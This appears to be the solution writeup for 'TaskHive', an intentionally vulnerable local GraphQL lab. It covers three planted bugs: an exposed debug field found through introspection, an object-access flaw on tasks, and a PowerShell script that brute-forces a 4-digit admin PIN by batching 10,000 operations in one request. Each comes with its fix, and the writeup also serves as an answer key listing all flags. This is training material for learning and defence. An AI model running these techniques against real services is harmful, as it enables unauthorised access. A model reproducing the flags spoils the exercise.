# TaskHive — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution taskhive`.

Start with `bountylab start taskhive`, then open `http://127.0.0.1:18085/graphql`
(GraphiQL). Test accounts: `alice@test.local / Alice#2026`,
`bob@test.local / Bob#2026`.

```graphql
mutation {
  login(email: "alice@test.local", password: "Alice#2026")
}
```

Use the returned token in the queries below.

---

## 1. `introspection-debug-field` (high, CWE-200, 350 points)

**Root cause:** introspection is enabled and the schema contains an
undocumented `debugDump` query that requires no authentication.

1. Ask the schema for every query field:

```graphql
{
  __schema {
    queryType { fields { name description } }
  }
}
```

`debugDump` appears (with no description, unlike the documented fields).

2. Call it:

```graphql
{
  debugDump
}
```

It returns a JSON blob whose `internalNote` is:

```
FLAG{gr4phql_1ntr0sp3ct10n_l34ks_d3bug_f13lds}
```

**Fix:** don't ship debug fields; disable introspection in production
(`validationRules: [NoSchemaIntrospectionCustomRule]`) and require auth on
everything.

---

## 2. `task-idor` (high, CWE-639, 350 points)

**Root cause:** `task(id)` never checks the caller or the owner.

```graphql
{
  task(id: 2) { id title notes owner { email } }
}
```

Task 2 belongs to Bob and its `notes` contain:

```
FLAG{t4sk_1d0r_4ny_0bj3ct_by_1d}
```

**Fix:** take the session from the request (not from a query argument),
and filter by owner (`tasks.find(t => t.id === id && t.owner === user.id)`).

---

## 3. `batched-pin-bruteforce` (critical, CWE-307, 500 points)

**Root cause:** `adminPanel(pin)` accepts a 4-digit PIN with no rate limit,
and the endpoint accepts **an array of operations in one HTTP request**,
so per-request limits are meaningless.

1. Build a batch of 10,000 guesses (0000–9999) and send it as a JSON array:

```powershell
$ops = 0..9999 | ForEach-Object {
  @{ query = 'mutation($p: String!) { adminPanel(pin: $p) }'; variables = @{ p = $_.ToString('0000') } }
}
$ops | ConvertTo-Json -Depth 5 | Set-Content batch.json
curl.exe -s -X POST http://127.0.0.1:18085/graphql -H "Content-Type: application/json" --data-binary "@batch.json" > results.json
```

2. Find the successful one:

```powershell
$results = Get-Content results.json -Raw | ConvertFrom-Json
$hit = $results | Where-Object { $_.data.adminPanel } | Select-Object -First 1
$hit.data.adminPanel
```

```
Welcome, admin. The flag is FLAG{b4tch1ng_brut3_f0rc3s_th3_4dm1n_p1n}
```

(The PIN is `4821`.)

**Fix:** long, random secrets; rate limit per account and per operation
(count batched operations, not HTTP requests); lock out after a few
failures.

---

## Flags

Submit each with `bountylab submit taskhive <flag>`. When all three are
found, `bountylab solution taskhive` prints this writeup.
